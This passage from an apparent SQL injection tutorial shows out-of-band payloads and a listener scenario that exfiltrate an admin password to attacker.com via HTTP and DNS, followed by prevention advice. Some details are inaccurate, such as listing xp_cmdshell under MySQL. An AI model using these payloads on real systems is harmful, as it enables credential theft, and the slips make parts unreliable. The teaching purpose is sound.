SELECT UTL_HTTP.REQUEST('http://attacker.com/?data=' || (SELECT password FROM users WHERE username='admin')) FROM dual;
```

✅ **Trigger a DNS request to exfiltrate data**

```sql
SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT password FROM users WHERE username='admin') || '.attacker.com') FROM dual;
```

---

## **📌 9.4 Example Attack Scenario**

**1️⃣ Attacker sets up a listener:**

```bash
sudo nc -nlvp 80
```

**2️⃣ Attacker injects payload into vulnerable input:**

```sql
SELECT UTL_HTTP.REQUEST('http://attacker.com/?data=' || (SELECT password FROM users WHERE username='admin')) FROM dual;
```

**3️⃣ Database sends an HTTP request to `attacker.com`:**

```bash
GET /?data=supersecretpassword HTTP/1.1
```

**4️⃣ Attacker extracts leaked credentials!** 🚀

---

## **📌 9.5 Preventing OOB-SQLi**

✅ **Disable external functions** like `UTL_HTTP.REQUEST`, `xp_cmdshell`, and `LOAD_FILE()`.  
✅ **Restrict outbound traffic** using firewalls.  
✅ **Sanitize and parameterize all user inputs.**  
✅ **Monitor DNS/HTTP logs** for suspicious traffic.

---

## **📌 9.6 Summary**

✅ **OOB-SQLi is useful when traditional Blind SQLi methods fail.**  
✅ **It relies on external requests (HTTP, DNS, FTP) to exfiltrate data.**  
✅ **Attackers must set up a listener before launching an attack.**  
✅ **Prevention includes disabling external functions and monitoring logs.**

🎯 **Next Step: SQLi Prevention Best Practices!** 🚀

---
# **10. SQL Injection Remediation**

---

## **📌 10.1 Why Prevent SQL Injection?**

SQL Injection (SQLi) can:

- **Steal sensitive data** (e.g., credentials, personal info).
- **Modify or delete** database records.
- **Compromise authentication** (e.g., bypass logins).
- **Gain full control over a database** (leading to Remote Code Execution).

To **secure applications**, developers must follow **best practices** to prevent SQLi.

---

## **📌 10.2 Preventing SQL Injection**

### **🛠️ 1. Use Prepared Statements (Parameterized Queries)**

Prepared Statements ensure that **SQL and user input are treated separately**, preventing malicious injection.

✅ **Secure Example (Using Python - SQLite)**

```python
import sqlite3

conn = sqlite3.connect('secure.db')
cursor = conn.cursor()

# Secure query using a prepared statement
username = input("Enter username: ")
password = input("Enter password: ")

cursor.execute("SELECT * FROM users WHERE username = ? AND password = ?", (username, password))

result = cursor.fetchone()
if result:
    print("Login successful!")
else:
    print("Invalid credentials!")
```

🚀 **Why It Works:**

- The `?` placeholders ensure **user input is handled separately** from the SQL structure.
- Prevents **modification of SQL syntax** by an attacker.

---

### **🛠️ 2. Use Input Validation**

Input validation restricts **user input to expected values**.

✅ **Allow-List Example (Only Allow Letters and Numbers)**

```python
import re

def is_valid_input(user_input):
    return bool(re.match(r"^[a-zA-Z0-9]+$", user_input))

username = input("Enter username: ")

if is_valid_input(username):
    print("Valid input!")
else:
    print("Invalid characters detected!")
```

🚀 **Why It Works:**

- Blocks **dangerous characters** like `'`, `"`, `;`, `--`, etc.
- Reduces **risk of SQL injection**.

---

### **🛠️ 3. Escape User Input**

Escaping ensures **special SQL characters** are **neutralized**.

✅ **MySQL Example (Using `pymysql`)**

```python
import pymysql

conn = pymysql.connect(host='localhost', user='root', password='password', db='secure_db')
cursor = conn.cursor()

username = "admin'; DROP TABLE users; --"
escaped_username = pymysql.converters.escape(username)

query = f"SELECT * FROM users WHERE username = '{escaped_username}'"
cursor.execute(query)
```

🚀 **Why It Works:**

- `pymysql.converters.escape()` **escapes dangerous characters** before execution.
- Prevents malicious queries from **altering the SQL structure**.

---

### **🛠️ 4. Use Least Privilege Access**

Grant **only necessary database permissions** to **reduce SQLi impact**.

✅ **Best Practices:**

- **Create separate database users** for different tasks (e.g., read-only user for public queries).
- **Deny DROP, DELETE, and UPDATE permissions** where not needed.
- **Use Role-Based Access Control (RBAC)** to restrict privileges.

🚀 **Why It Works:**

- If an attacker **exploits SQLi**, they **won’t be able to modify or delete critical data**.

---

### **🛠️ 5. Disable Dangerous SQL Functions**

Disable **high-risk database functions** such as: ❌ **MySQL:** `LOAD_FILE()`, `INTO OUTFILE`, `xp_cmdshell()`  
❌ **PostgreSQL:** `pg_sleep()`, `pg_read_file()`  
❌ **Oracle:** `UTL_HTTP.REQUEST()`

✅ **Secure MySQL Configuration**

```sql
SET GLOBAL local_infile = 0;
REVOKE FILE ON *.* FROM 'dbuser'@'localhost';
```

🚀 **Why It Works:**

- Prevents **data exfiltration** and **command execution**.

---

## **📌 10.3 Summary**

✅ **Prepared Statements (Parameterized Queries)** ✅ **Input Validation (Allow Lists & Regex)** ✅ **Escape User Input Properly** ✅ **Use Least Privilege Database Access** ✅ **Disable Dangerous SQL Functions**

🚀 **Following these best practices significantly reduces the risk of SQL Injection!**

---
